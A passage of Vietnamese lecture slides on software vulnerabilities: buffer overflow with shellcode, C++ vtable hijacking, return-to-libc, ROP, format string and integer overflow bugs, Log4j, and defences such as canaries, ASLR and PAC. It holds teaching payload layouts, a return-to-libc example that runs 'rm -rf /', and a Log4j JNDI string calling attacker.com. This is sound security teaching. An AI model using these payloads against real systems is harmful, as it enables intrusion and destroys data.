(name) SHELLCODE
…
53
54


![is-lec-b07 trang 27](../assets/is-lec-b07/p0027.webp)


## Trang 28 — Code Injection – Hệ quả
<a id="p28"></a>

28
Code Injection – Hệ quả
55
void vulnerable(void)
{
char name[20];
gets(name);
}
int main(void) {
vulnerable();
return 0;
}
vulnerable:
...
call gets
addl $4, %esp
movl %ebp, %esp
popl %ebp
ret
main:
...
call vulnerable
...
EIP
ESP
EBP
Đầu vào:
SHELLCODE + 'A' * 12
+ '\x40\xcd\xff\xbf'
?
Kết thúc hàm vulnerable: khôi phục EBP bằng SFP, bởi vậy EBP trỏ tới ô nhớ có địa chỉ 'AAAA’. Hiện tại điều này chưa gây ảnh hưởng gì. Tuy nhiên, sau đó lỗi có thể phát sinh khi hàm caller trả về.
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
'\x00'
(RIP) 0xbfffcd40
(SFP) 'AAAA'
(name) 'AAAA'
(name) 'AAAA'
(name) SHELLCODE
(name) SHELLCODE
(name) SHELLCODE
…
Code Injection – Hệ quả
56
void vulnerable(void)
{
char name[20];
gets(name);
}
int main(void) {
vulnerable();
return 0;
}
vulnerable:
...
call gets
addl $4, %esp
movl %ebp, %esp
popl %ebp
ret
main:
...
call vulnerable
...
ESP
EBP
Đầu vào:
SHELLCODE + 'A' * 12
+ '\x40\xcd\xff\xbf'
?
Kết thúc hàm vulnerable: khôi phục EIP bằng RIP, bởi vậy EIP trỏ tới ô nhớ chứa shellcode. EIP sh # _ ...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
'\x00'
(RIP) 0xbfffcd40
(SFP) 'AAAA'
(name) 'AAAA'
(name) 'AAAA'
(name) SHELLCODE
(name) SHELLCODE
(name) SHELLCODE
…
55
56


![is-lec-b07 trang 28](../assets/is-lec-b07/p0028.webp)


## Trang 29 — Lỗ hổng khi truy cập vùng nhớ heap
<a id="p29"></a>

29
Lỗ hổng khi truy cập vùng nhớ heap
- Heap overflow:
- Đối tượng được cấp phát bộ nhớ trong heap (malloc, new)
- Không kiểm soát dữ liệu được ghi vào bộ đệm
- Dữ liệu tràn ra khỏi bộ đệm ghi đè vào vùng dữ liệu, con trỏ khác
- Hậu quả: mã độc được thực thi, luồng chương trình bị thay đổi
- Use-after-free:
- Một đối tượng được giải phóng bộ nhớ quá sớm(free, delete)
- Kẻ tấn công xin cấp phát bộ nhớ, mà có thể sẽ được cấp phát vùng nhớ vừa được giải phóng
- Kẻ tấn công ghi dữ liệu độc hại vào vùng nhớ
- Chương trình truy cập vào vùng nhớ mà đã được giải phóng và sử dụng dữ liệu độc hại
57
Heap overflow: C++ vtables
- C++ là một ngôn ngữ lập trình hướng đối tượng
- Mỗi lớp sẽ được khai báo cùng với các thuộc tính và phương thức
- Khi đối tượng được khởi tạo, một vùng nhớ trong heap được cấp phát
- Quản lý vùng nhớ của đối tượng:
- Mỗi lớp có một bảng ảo(vtable: chứa con trỏ tới các phương thức)
- Khi đối tượng được khởi tạo, con trỏ vtable(thường đặt ở đầu đối tượng) trỏ tới vùng nhớ chứa bảng ảo của lớp
- Thực thi phương thức: Xác định địa chỉ của phương thức theo độ lệch với con trỏ vtable
58
57
58


![is-lec-b07 trang 29](../assets/is-lec-b07/p0029.webp)


## Trang 30 — C++ vtables
<a id="p30"></a>

30
C++ vtables
59
x là một đối tượng của ClassX.
y là một đối tượng của ClassY.
...
instance variable of y
address of vtable of y
...
...
instance variable of x
instance variable of x
address of vtable of x
Heap
...
address of method bar
address of method foo
...
address of method bar
address of method foo
...
method bar of ClassY
...
method foo of ClassY
...
...
method bar of ClassX
...
method foo of ClassX
...
Code
ClassX vtable
ClassY vtable
C++ vtables
60
...
instance variable of y
address of vtable of y
...
...
instance variable of x
instance variable of x
address of vtable of x
Heap
...
address of method bar
address of method foo
...
address of method bar
address of method foo
...
method bar of ClassY
...
method foo of ClassY
...
...
method bar of ClassX
...
method foo of ClassX
...
Code
ClassX vtable
ClassY vtable
Để thực thi một phương thức của y:
(1) Theo con trỏ vtable của y tới bảng vtable của ClassY
(2) Theo con trỏ trong bảng vtable tới vùng nhớ chứa mã thực thi của phương thức
59
60


![is-lec-b07 trang 30](../assets/is-lec-b07/p0030.webp)


## Trang 31 — C++ vtables
<a id="p31"></a>

31
C++ vtables
61
Giả sử lỗi tràn bộ đệm xuất hiện cho phép làm tràn thuộc tính nào đó của x, giá trị con trỏ vtable của y có thể bị ghi đè
...
instance variable of y
address of vtable of y
address of SHELLCODE
SHELLCODE
instance variable of x
instance variable of x
address of vtable of x
Heap
...
address of method bar
address of method foo
...
address of method bar
address of method foo
...
method bar of ClassY
...
method foo of ClassY
...
...
method bar of ClassX
...
method foo of ClassX
...
Code
ClassX vtable
ClassY vtable
Buffer Overflow – Phòng chống
- Secure Coding: sử dụng các hàm an toàn có kiểm soát kích thước dữ liệu đầu vào.
- fgets(), strlcpy(), strlcat()…
- Stack Shield:
- Lưu trữ địa chỉ trả về vào vùng nhớ bảo vệ không thể bị ghi đè
- Sao chép địa chỉ trả về từ vùng nhớ bảo vệ
- Stack Guard: sử dụng các giá trị canh giữ (canary) để phát hiện mã nguồn bị chèn
- Non-executable pages: Không cho phép thực thi mã nguồn trong một số loại trang nhớ, ví dụ: stack
- Linux: sysctl -w kernel.exec-shield=0
- Vẫn bị khai thác bởi kỹ thuật return-to-libc, return-oriented programming
62
61
62


![is-lec-b07 trang 31](../assets/is-lec-b07/p0031.webp)


## Trang 32 — Sử dụng giá trị canh giữ - Ví dụ
<a id="p32"></a>

32
Sử dụng giá trị canh giữ - Ví dụ
63
callee()
{
int canary = random;
char buffer[4];
...
if(canary!=random)
//detect attack
else return;
}
static int random;
caller()
{
random = rand();
callee();
}
&arg1
00 00 00 00
buffer
4d 65 21 00
canary
&arg1
buffer
4d 65 21 00 %eip
canary
Buffer Overflow attack
Sử dụng giá trị canh giữ - Hạn chế
- Rò rỉ giá trị canh giữ: đối phương ghi đè giá trị canh giữ bằng giá trị của chính nó
- Bất kỳ lỗ hổng nào làm rò rỉ bộ nhớ stack đều cho phép kẻ tấn công xác định được giá trị canh giữ. Ví dụ: lỗ hổng xâu định dạng
- Vòng tránh giá trị canh giữ:
- Giá trị canh giữ có tác dụng khi các hàm nhận dữ liệu đầu vào ghi dữ liệu liên tục từ địa chỉ thấp đến địa chỉ cao.
- Một vài kỹ thuật tấn công cho phép ghi vòng quang giá trị canh giữ:
- Khai thác lỗ hổng xâu định dạng cho phép ghi vào ô bất kỳ
- Tràn bộ đệm trong vùng nhớ heap
- Khai thác lỗ hổng trong C++ vtable
- Kẻ tấn công có thể đoán giá trị canh giữ
64
63
64


![is-lec-b07 trang 32](../assets/is-lec-b07/p0032.webp)


## Trang 33 — Non-executable pages – Hạn chế
<a id="p33"></a>

33
Non-executable pages – Hạn chế
- Kỹ thuật này không thể ngăn cản kẻ tấn công lợi dụng mã thực thi đã được nạp sẵn trong bộ nhớ.
- Ví dụ: các hàm thư viện chuẩn của C (libc), hàm lời gọi hệ thống
- Phần lớn các chương trình thường sử dụng các hàm mà mã nguồn đã được nạp vào bộ nhớ
- Các kỹ thuật khai thác:
- Return-to-libc: ghi đè giá trị RIP để nhảy tới hàm trong thư viện chuẩn của C, hoặc hàm lời gọi hệ thống
- Return-oriented programming (ROP): tạo shellcode mà nó sử dụng một phần mã thực thi đã được nạp
65
Return-to-libc: Ví dụ
- Kẻ tấn công muốn thực thi system(“rm -rf /“)
66
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
RIP của main
SFP của main
RIP của vulnerable
SFP của vulnerable
name
name
name
name
name
&name(tham số của gets)
void vulnerable(void)
{
char name[20];
gets(name);
}
int main(void) {
vulnerable();
return 0;
}
system:
...
vulnerable:
...
call gets
addl $4, %esp
movl %ebp, %esp
popl %ebp
ret
main:
...
call vulnerable
...
EIP
ESP
EBP
65
66


![is-lec-b07 trang 33](../assets/is-lec-b07/p0033.webp)


## Trang 34 — Return-to-libc: Ví dụ
<a id="p34"></a>

34
Return-to-libc: Ví dụ
- Kẻ tấn công muốn thực thi system(“rm -rf /“)
67
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
'\0'
'/'
' '
'f'
'r'
'-'
' '
'm'
'r'
[address of "rm -rf /"]
'BBBB'
[address of system()]
'AAAA'
'AAAA'
'AAAA'
'AAAA'
'AAAA'
'AAAA'
&name(tham số của gets)
void vulnerable(void)
{
char name[20];
gets(name);
}
int main(void) {
vulnerable();
return 0;
}
system:
...
vulnerable:
...
call gets
addl $4, %esp
movl %ebp, %esp
popl %ebp
ret
main:
...
call vulnerable
...
EIP
ESP
EBP
'A' * 24
+ [address of system()]
+ 'B' * 4
+ [address of "rm -rf /"]
+ "rm -rf /"
?
Return-to-libc: Ví dụ
- Kẻ tấn công muốn thực thi system(“rm -rf /“)
68
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
'\0'
'/'
' '
'f'
'r'
'-'
' '
'm'
'r'
[address of "rm -rf /"]
'BBBB'
[address of system()]
'AAAA'
'AAAA'
'AAAA'
'AAAA'
'AAAA'
'AAAA'
&name(tham số của gets)
void vulnerable(void)
{
char name[20];
gets(name);
}
int main(void) {
vulnerable();
return 0;
}
system:
...
vulnerable:
...
call gets
addl $4, %esp
movl %ebp, %esp
popl %ebp
ret
main:
...
call vulnerable
...
EIP ESP
EBP
?
Khi hàm vulnerable trả về, con trỏ EIP nhảy tới hàm system, và tham số được truyền vào là 4 byte trên con trỏ ESP, tức là địa chỉ của xâu "rm
-rf /"!
67
68


![is-lec-b07 trang 34](../assets/is-lec-b07/p0034.webp)


## Trang 35 — Return-oriented programming (ROP)
<a id="p35"></a>

35
Return-oriented programming (ROP)
- Thay vì thực thi toàn bộ một hàm, có thể thực thi các mảnh của các hàm được đặt ở các vị trí khác nhau.
- Không cần EIP phải nhảy tới đầu hàm mà chỉ cần nhảy tới vị trí ở giữa hàm mà có đoạn mã cần thực hiện
- Gadget: một đoạn mã nhỏ chứa các lệnh đã được nạp vào trong bộ nhớ:
- Thường kết thúc bởi lệnh ret
- Không phải là một hàm đầy đủ
- Chiến thuật của ROP: ghi đè một chuỗi các địa chỉ trả về, bắt đầu ở ô nhớ chứa giá trị RIP
- Mỗi địa chỉ trả về trỏ tới 1 gadget
- Gadget thực thi và kết thúc với một lệnh ret
- Lệnh ret thực thi khiến cho EIP nhảy tới gadget tiếp theo
69
ROP – Ví dụ
- Giả sử shellcode cần thực hiện
2 lệnh sau:
mov $1, %eax
xor %eax, %ebx
- Các lệnh này nằm trong 2 hàm
đã được nạp vào bộ nhớ:
foo:
...
<foo+7> add $4, %esp
<foo+10> xor %eax, %ebx
<foo+12> ret
bar:
...
<bar+22> and $1, %edx
<bar+25> mov $1, %eax
<bar+30> ret
70
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
RIP của main
SFP của main
RIP của vulnerable
SFP của vulnerable
name
name
name
name
name
&name(tham số của gets)
69
70


![is-lec-b07 trang 35](../assets/is-lec-b07/p0035.webp)


## Trang 36 — ROP – Ví dụ
<a id="p36"></a>

36
ROP – Ví dụ
71
Khai thác:
'A' * 24
+ [address of <bar+25>]
+ [address of <foo+10>]
+ ... (more chains)
foo:
add $4, %esp
xor %eax, %ebx
ret
bar:
...
and $1, %edx
mov $1, %eax
ret
vulnerable:
...
call gets
add $4, %esp
mov %ebp, %esp
pop %ebp
ret
main:
...
call vulnerable
...
void vulnerable(void)
{
char name[20];
gets(name);
}
int main(void) {
vulnerable();
return 0;
}
EIP
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
...
RIP của main
SFP của main
RIP của vulnerable
SFP của vulnerable
name
name
name
name
name
&name(tham số của gets)
ESP
EBP
ROP – Ví dụ
72
...
...
...
...
...
...
...
...
[ROP chain address]
[ROP chain address]
[ROP chain address]
[ROP chain address]
[ROP chain address]
[address of <foo+10>]
[address of <bar+25>]
'AAAA'
'AAAA'
'AAAA'
'AAAA'
'AAAA'
'AAAA'
&name(tham số của gets)
Khai thác:
'A' * 24
+ [address of <bar+25>]
+ [address of <foo+10>]
+ ... (more chains)
foo:
add $4, %esp
xor %eax, %ebx
ret
bar:
...
and $1, %edx
mov $1, %eax
ret
vulnerable:
...
call gets
add $4, %esp
mov %ebp, %esp
pop %ebp
ret
main:
...
call vulnerable
...
void vulnerable(void)
{
char name[20];
gets(name);
}
int main(void) {
vulnerable();
return 0;
}
EIP
ESP
EBP
71
72


![is-lec-b07 trang 36](../assets/is-lec-b07/p0036.webp)


## Trang 37 — ROP – Ví dụ
<a id="p37"></a>

37
ROP – Ví dụ
73
...
...
...
...
...
...
...
...
[ROP chain address]
[ROP chain address]
[ROP chain address]
[ROP chain address]
[ROP chain address]
[address of <foo+10>]
[address of <bar+25>]
'AAAA'
'AAAA'
'AAAA'
'AAAA'
'AAAA'
'AAAA'
&name(tham số của gets)
foo:
add $4, %esp
xor %eax, %ebx
ret
bar:
...
and $1, %edx
mov $1, %eax
ret
vulnerable:
...
call gets
add $4, %esp
mov %ebp, %esp
pop %ebp
ret
main:
...
call vulnerable
...
void vulnerable(void)
{
char name[20];
gets(name);
}
int main(void) {
vulnerable();
return 0;
}
EIP
ESP
EBP
ROP – Ví dụ
74
...
...
...
...
...
...
...
...
[ROP chain address]
[ROP chain address]
[ROP chain address]
[ROP chain address]
[ROP chain address]
[address of <foo+10>]
[address of <bar+25>]
'AAAA'
'AAAA'
'AAAA'
'AAAA'
'AAAA'
'AAAA'
&name(tham số của gets)
foo:
add $4, %esp
xor %eax, %ebx
ret
bar:
...
and $1, %edx
mov $1, %eax
ret
vulnerable:
...
call gets
add $4, %esp
mov %ebp, %esp
pop %ebp
ret
main:
...
call vulnerable
...
void vulnerable(void)
{
char name[20];
gets(name);
}
int main(void) {
vulnerable();
return 0;
}
EIP
ESP
EBP
73
74


![is-lec-b07 trang 37](../assets/is-lec-b07/p0037.webp)


## Trang 38 — ROP – Ví dụ
<a id="p38"></a>

38
ROP – Ví dụ
75
...
...
...
...
...
...
...
...
[ROP chain address]
[ROP chain address]
[ROP chain address]
[ROP chain address]
[ROP chain address]
[address of <foo+10>]
[address of <bar+25>]
'AAAA'
'AAAA'
'AAAA'
'AAAA'
'AAAA'
'AAAA'
&name(tham số của gets)
foo:
add $4, %esp
xor %eax, %ebx
ret
bar:
...
and $1, %edx
mov $1, %eax
ret
vulnerable:
...
call gets
add $4, %esp
mov %ebp, %esp
pop %ebp
ret
main:
...
call vulnerable
...
void vulnerable(void)
{
char name[20];
gets(name);
}
int main(void) {
vulnerable();
return 0;
}
EIP
ESP
EBP
Lệnh ret luôn lấy ra giá
trị ở đỉnh stack và gán
cho con trỏ EIP, do đó
con trỏ này di chuyển
theo chuỗi địa chỉ đã
được nạp vào
Buffer Overflow – Phòng chống
- Mã xác thực con trỏ(PAC - Pointer
Authentication Code)
- Bộ xử lý 64-bit: sử dụng con trỏ có kích thước 64 bit
- Định địa chỉ được cho 2^64 ô nhớ ~ 18 tỉ GB
- Các hệ thống máy tính hiện đại: chỉ cần tối đa 42 bit để định địa chỉ
- Số bit không được sử dụng: 22 bit
- PAC được gán cho 22 bit không được sử dụng:
- Sử dụng các thuật toán để sinh PAC từ giá trị bí mật do
CPU sinh
- Các chương trình không thể truy cập giá trị bí mật này
- Đã được triển khai trên kiến trúc ARM v8.3
76
75
76


![is-lec-b07 trang 38](../assets/is-lec-b07/p0038.webp)


## Trang 39 — Buffer Overflow – Phòng chống
<a id="p39"></a>

39
Buffer Overflow – Phòng chống
- Address Space Layout Randomization(ASLR)
77
0xffffffff
0x00000000
0x08048000
0xc0000000
Xác định ở thời điểm
biên dịch
Thay đổi khi thực thi
Thiết lập khi tiến trình
bắt đầu
Không gian địa chỉ của
thiết bị vào-ra Unused
Kernel
Text
Data
BSS
Heap
Stack
cmdline & env
Nạp vào với địa chỉ
bắt đầu của mỗi
vùng là ngẫu nhiên
ASLR
- Address Space Layout Randomization(ASLR): đặt mỗi vùng nhớ vào một địa chỉ khác nhau mỗi lần chương trình chạy:
- Kẻ tấn công không thể biết được vị trí của shellcode vì địa chỉ thay đổi mỗi lần chương trình chạy
- ASLR xáo trộn vị trí của các vùng nhớ
- Đặt ngẫu nhiên vùng nhớ stack: Không thể thực thi shellcode trong vùng nhớ stack mà không biết địa chỉ của stack
- Đặt ngẫu nhiên vùng nhớ heap: Không thể thực thi shellcode trong vùng nhớ heap mà không biết địa chỉ của heap
- Đặt ngẫu nhiên vùng nhớ code: Không thể xây dựng chuỗi địa chỉ của ROP hoặc tấn công return-to-libc mà không biết địa chỉ của code
78
77
78


![is-lec-b07 trang 39](../assets/is-lec-b07/p0039.webp)


## Trang 40 — ASLR – Hạn chế
<a id="p40"></a>

40
ASLR – Hạn chế
- Giá trị RIP luôn nằm ở 4 byte phía trên SFP
- Nếu chương trình có lỗ hổng xâu định dạng, giá trị của
SFP có thể bị lộ
→Lộ địa chỉ con trỏ stack
→Lộ địa chỉ RIP, con trỏ vtable, con trỏ hàm…
- Đoán địa chỉ của shellcode
- Trong bộ nhớ phân trang, mỗi trang nhớ có kích thước
4KB ~ 12 bit địa chỉ
- Số bit cần đoán trên hệ thống 32 bit: 32 – 12 = 20 bit
- Số bit cần đoán trên hệ thống 64 bit, với địa chỉ là 48 bit: 48 – 12 = 36 bit
79
Kết hợp các kỹ thuật phòng chống
- Tại sao?
- Các kỹ thuật có thể cộng hưởng để tăng hiệu quả lẫn nhau
- Buộc kẻ tấn công phải tìm ra nhiều lỗ hổng để khai thác thành công
- Bảo vệ theo chiều sâu
- Ví dụ: kết hợp ASLR và non-executable pages
- Không thể sử dụng mã thực thi có sẵn trong bộ nhớ
- Không thể sử dụng shellcode ghi vào stack
- Để vượt qua đồng thời hai kỹ thuật phòng chống:
(1) Cần tìm cách để phát lộ địa chỉ của vùng nhớ
(2) Tìm cách để ghi chuỗi địa chỉ trả về ROP vào bộ nhớ
80
79
80


![is-lec-b07 trang 40](../assets/is-lec-b07/p0040.webp)


## Trang 41 — Kết hợp phòng chống: Apple iOS
<a id="p41"></a>

41
Kết hợp phòng chống: Apple iOS
- Các kỹ thuật bảo vệ bộ nhớ trên Apple iOS:
- ASLR sử dụng cho ứng dụng và nhân hệ điều hành
- Non-executable pages được sử dụng bất kỳ vị trí nào có thể
- Mỗi ứng dụng được thực thi trong một vùng sandbox
- Kỹ thuật khai thác “đinh ba”(trident exploit)
- Được phát triển bởi công ty NSO (Isreal)
- Khai thác lỗ hổng của trình duyệt Safari để thực thi mã độc trong sandbox
- Khai thác lỗ hổng khác để đọc được vùng nhớ stack của nhân hệ điều hành
- Khai thác lỗ hổng trong hệ điều hành để thực thi mã độc
81
Kích hoạt phòng chống
- Phần lớn kỹ thuật phòng chống rất hiệu quả và không ảnh hưởng đáng kể tới hiệu năng
- Các kỹ thuật có thể mặc định được kích hoạt hoặc không
- Khi các kỹ thuật không được kích hoạt mặc định thì mặc định này thường được sử dụng → kẻ tấn công dễ dàng khai thác hơn
- Ví dụ: Cisco ASA bị khai thác bởi công cụ
EXTRABACON của NSA
82
81
82


![is-lec-b07 trang 41](../assets/is-lec-b07/p0041.webp)


## Trang 42 — 3. Một số lỗ hổng phần mềm khác
<a id="p42"></a>

42
3. Một số lỗ hổng phần mềm khác
83
Lỗ hổng xâu định dạng
- Format String: Xâu định dạng vào ra dữ liệu
- Lỗ hổng Format String: xâu định dạng không phù hợp với danh sách tham số
- Ví dụ
84
void func()
{
char buf[32];
if(fgets(buf, sizeof(buf),stdin) == NULL)
return;
printf(buf); //Sửa: printf(“%s”, buf);
}
&fmt
%ebp %eip
printf’s stack frame Caller’s stack
frame
printf(char * fmt, [value list])
“%d”
printf(“%d”);
[value list]
83
84


![is-lec-b07 trang 42](../assets/is-lec-b07/p0042.webp)


## Trang 43 — Lỗ hổng xâu định dạng: Ví dụ
<a id="p43"></a>

43
Lỗ hổng xâu định dạng: Ví dụ
- Đọc dữ liệu nhạy cảm
85
char buf[64];
void vulnerable(void) {
char *secret_string = "secret";
int secret_number = 42;
if (fgets(buf, 64, stdin) == NULL)
return;
printf(buf);
}
...
RIP of vulnerable
SFP of vulnerable
secret_string
secret_number
&buf [arg to printf]
RIP of printf
SFP of printf
[printf frame]
'\0'
's'
'%'
'd'
'%'
'\0'
'\0'
't'
'e'
's'
'e'
'c'
'r'
Input: %d%s
Với đối số truyền vào, hàm printf("%d%s") được thực thi. printf nhận đối số arg0, và thấy có 2 ký tự định dạng, vì vậy sẽ “trông chờ” thêm 2 đối số arg1 và arg2 arg0 arg1 arg2 buf
Output:
42secret
Lỗ hổng xâu định dạng
- buf = “%d” → thực thi lệnh printf(“%d”);
- Hiển thị 4 byte phía trước địa chỉ đầu tiên của stack frame của hàm printf
- buf = “%s” → thực thi lệnh printf(“%s”);
- Hiển thị các byte cho tới khi gặp ký tự kết thúc xâu
- buf = “%d%d%d…” → thực thi printf(“%d%d%d…”)
- Hiển thị chuỗi byte dưới dạng số nguyên
- printf(“%x%x%x…”)
- Hiển thị chuỗi byte dưới dạng hexa
- printf(“…%n”):
- Ghi số byte đã hiển thị vào vùng nhớ
86
85
86


![is-lec-b07 trang 43](../assets/is-lec-b07/p0043.webp)


## Trang 44 — Lỗ hổng xâu định dạng: Ghi đè
<a id="p44"></a>

44
Lỗ hổng xâu định dạng: Ghi đè
87
%s
%ebp %eip
printf’s stack frame Caller’s stack
frame
args
%ebp %eip
11
[value list]
printf(“Hello World%n”);
Hiểu nhầm
printf(char * fmt, [value list])
printf(“Hello World%n”, n);
Format string
Hello
World%n
%ebp %eip args
%ebp %eip
11
Có lỗi
Không có lỗi
Lỗ hổng tràn số nguyên
- Trong máy tính, số nguyên được biểu diễn bằng trục số tròn. Dải biểu diễn:
- Số nguyên có dấu: [–2n – 1, 2n–1 – 1]
- Số nguyên không dấu: [0, 2^n – 1]
- Integer Overflow: Biến số nguyên của chương trình nhận một giá trị nằm ngoài dải biểu diễn. Ví dụ
- Số nguyên có dấu: 0x7ff..f + 1 = 0x80..0,
- Số nguyên không dấu: 0xff..f + 1 = 0x0, 0x0 – 1 = 0xff...f
- Ngôn ngữ bị ảnh hưởng: Tất cả
- Việc không kiểm soát hiện tượng tràn số nguyên có thể dẫn đến các truy cập các vùng nhớ mà không thể kiểm soát.
88
87
88


![is-lec-b07 trang 44](../assets/is-lec-b07/p0044.webp)


## Trang 45 — Lỗ hổng tràn số nguyên – Ví dụ 1
<a id="p45"></a>

45
Lỗ hổng tràn số nguyên – Ví dụ 1
- Lỗ hổng nằm ở đâu?
89
#define MAX 1024
void vul_func1()
{
char buff[1024];
int len = recv_len_from_client();//len is length of
//message from client
char *mess = recv_mess_from_client();
if (len > 1024)
printf (“Too large”);
else
memcpy(buff, mess, len);
}
memcpy(void* dst, void* src, unsigned int size) len = -1 = 0xffffffff < 1024 memcpy(buff, mess, 0xffffffff) → buffer overflow
Lỗ hổng tràn số nguyên – Ví dụ 2
- Lỗ hổng nằm ở đâu?
90
int main()
{
int *arr;
int len;
printf(“Number of items: ”); scanf(“%d”, &len);
arr = (int *) malloc(len * sizeof(int));
for(int i = 0; i < len; i++)
scanf(“%d”, arr[i]);
return 0;
}
void * malloc(unsigned int size)
Khi nào thì vùng nhớ có kích thước 4*n không đủ chỗ chứa cho n phần tử số nguyên?
Có xảy ra 4*n = 0 khi n≠0?
n = 0100 0000 0000 0000 = 0x4000
4*n = 0x0000
89
90


![is-lec-b07 trang 45](../assets/is-lec-b07/p0045.webp)


## Trang 46 — Lỗ hổng serialization
<a id="p46"></a>

46
Lỗ hổng serialization
- Serialization: cơ chế của ngôn ngữ lập trình cho phép chuyển một đối tượng bất kỳ thành một file hoặc luồng byte vào ra
- File hoặc luồng byte có thể được chuyển cho một chương trình khác sử dụng.
- Deserialization: Thực hiện chuyển ngược lại
- Phổ biến trong nhiều ngôn ngữ: Java, C#, Python
- Không kiểm soát file/luồng byte đầu vào khi deserialization là một lỗ hổng của chương trình
- Kẻ tấn công có thể đưa dữ liệu độc hại và chương trình thực thi mã độc
91
Lỗ hổng serialization: Log4j
- Log4j là Java framework phổ biến nhất để ghi thông tin nhật ký của ứng dụng
- Log4j sử dụng JNDI (Java Naming & Directory
Interface) để lấy dữ liệu từ Internet
- Log4j phân tích cú pháp của xâu đầu vào chứa nội dung nhật ký mà ứng dụng tạo ra
- Lỗ hổng trong Log4j được công bố vào tháng
11/2021
- Một trong những lỗ hổng nguy hiểm nhất trong 10 năm
- Giả sử Log4j nhận được xâu
${jndi:ldap://attacker.com/pwnage}
- Log4j thực hiện deserialze đối tượng lấy được từ attacker.com
92
91
92


![is-lec-b07 trang 46](../assets/is-lec-b07/p0046.webp)


## Trang 47 — 4. Lập trình an toàn
<a id="p47"></a>

47
4. Lập trình an toàn
93
Ngôn ngữ không an toàn và an toàn
- Ngôn ngữ an toàn với bộ nhớ(memory-safe) được thiết kế để tự động kiểm tra biên truy cập và ngăn cản các truy cập không hợp lệ
→ngăn chặn được toàn bộ lỗ hổng truy cập bộ nhớ
- Ví dụ: Java, C#, Python, Go, Rust
- Tại sao ngôn ngữ không an toàn với bộ nhớ như
C/C++ vẫn được sử dụng
- Nguyên nhân thường được đề cập: hiệu năng của chương trình C/C++ tốt hơn
- Ví dụ: thu hồi bộ nhớ với C/C++ gần như ngay lập tức, với các ngôn ngữ khác thì thời gian thu hồi không xác định(có thể 10
- 100ms)
- Nguyên nhân thực tế: phần lớn các hệ thống ban đầu được viết bằng ngôn ngữ C
94
93
94


![is-lec-b07 trang 47](../assets/is-lec-b07/p0047.webp)


## Trang 48 — “Giai thoại” về hiệu năng
<a id="p48"></a>

48
“Giai thoại” về hiệu năng
- Trước kia, cần đánh đổi giữa an toàn và hiệu năng khi so sánh các ngôn ngữ lập trình
- Hiện tại, phần lớn các ngôn ngữ an toàn cho bộ nhớ có hiệu năng tương đương so với C
- Ví dụ: Go và Rust
- Ngoại lệ: hệ điều hành, games hiệu năng cao, phần mềm nhúng
- Các ngôn ngữ an toàn cho bộ nhớ “chậm hơn” cũng được cắm thêm các thư viện viết bằng C để cải thiện hiệu năng
95
Lập trình an toàn
- Yêu cầu: Viết mã nguồn chương trình để đạt được các mục tiêu an toàn bảo mật
- Bao gồm nhiều kỹ thuật khác nhau:
- Kiểm soát giá trị đầu vào
- Kiểm soát truy cập bộ nhớ chính
- Che giấu mã nguồn
- Chống dịch ngược
- Kiểm soát kết quả đầu ra
- Kiểm soát quyền truy cập
- …
- Bài này chỉ đề cập đến một số quy tắc và nhấn mạnh vào vấn đề truy cập bộ nhớ một cách an toàn
96
95
96


![is-lec-b07 trang 48](../assets/is-lec-b07/p0048.webp)


## Trang 49 — An toàn truy cập bộ nhớ
<a id="p49"></a>

49
An toàn truy cập bộ nhớ
- An toàn không gian(Spatial safety): thao tác chỉ nên truy cập vào đúng vùng nhớ đã xác định
- Nếu gọi:
- b: địa chỉ ô nhớ đầu tiên của vùng nhớ được chỉ ra
- p: địa chỉ cần truy cập tới
- e: địa chỉ ô nhớ cuối cùng của vùng nhớ được chỉ ra
- s: kích thước vùng nhớ mà con trỏ p truy cập tới
- Thao tác truy cập bộ nhớ chỉ an toàn khi và chỉ khi:
b ≤ p ≤ e – s
- Lưu ý: Các toán tử tác động trên p không làm thay đổi b và e.
97
An toàn không gian – Ví dụ
- Lỗi truy cập không an toàn về không gian gây ra các lỗ hổng như đã biết
98
int x = 0;
int *y = &x; // b = &x, e = &x + 4, s = 4 int *z = y + 1; // b = &x, e = &x + 4, s = 4
*y = 10; //OK: &x ≤ p = &x ≤ (&x + 4) - 4
*z = 10; //Fail: &x ≤ p = &x + 1 ≤ (&x + 4) - 4 char str[10]; //b = &str, e = &str + 10 str[5] = 'A'; //OK: &str ≤ p = &str + 5 ≤ (&str + 10) - 1 str[10] = 'F'; //Fail: &str ≤ p = &str + 10 ≤ (&str + 10) - 1
/
/
0a
00
00
00
00
x(chiếm 4 byte):
y z
b ≤ p ≤ e – s
97
98


![is-lec-b07 trang 49](../assets/is-lec-b07/p0049.webp)


## Trang 50 — An toàn truy cập bộ nhớ
<a id="p50"></a>

50
An toàn truy cập bộ nhớ
- An toàn thời gian(): thao tác chỉ truy cập vào vùng nhớ đã được khởi tạo:
- Đã cấp phát bộ nhớ
- Đã được khởi tạo giá trị
- Ví dụ: Vi phạm an toàn về thời gian
99
int n;
printf("%d", n); // Fail
int m = n + 1;
if (n)…
int *p;
*p = 0; // Fail
p = (int *) malloc(sizeof(int));
*p = 0; // OK
free(p);
p = 0; //Tại sao thao tác này là cần thiết?
100
int x = 5;
int *p;
p = (int *) malloc(sizeof(int));
*p = 0; // OK
free(p);
int **q = malloc(sizeof(int*)); //q có thể sẽ được cấp phát
//vùng nhớ vừa được giải phóng
*q = &x;
*p = 10;
**q = 5; //runtime error
x
p
q
stack
0
heap
10
….
Ô nhớ có địa chỉ là 10
99
100


![is-lec-b07 trang 50](../assets/is-lec-b07/p0050.webp)


## Trang 51 — Điều kiện truy cập bộ nhớ
<a id="p51"></a>

51
Điều kiện truy cập bộ nhớ
- Tiền điều kiện(precondition): điều kiện để câu lệnh/hàm được thực thi đúng đắn
- Hậu điều kiện(postcondition): khẳng định trạng thái đúng đắn của các đối tượng khi lệnh/hàm kết thúc
- Cách thức xây dựng điều kiện:
1) Xác định câu lệnh thực hiện thao tác truy cập bộ nhớ
2) Xác định các yêu cầu để truy cập đó là an toàn
3) Xác định những yêu cầu ở bước 2 đã đạt được do các câu lệnh lập trình khác
4) Các yêu cầu không đạt được ở bước 3 là điều kiện truy cập bộ nhớ
101
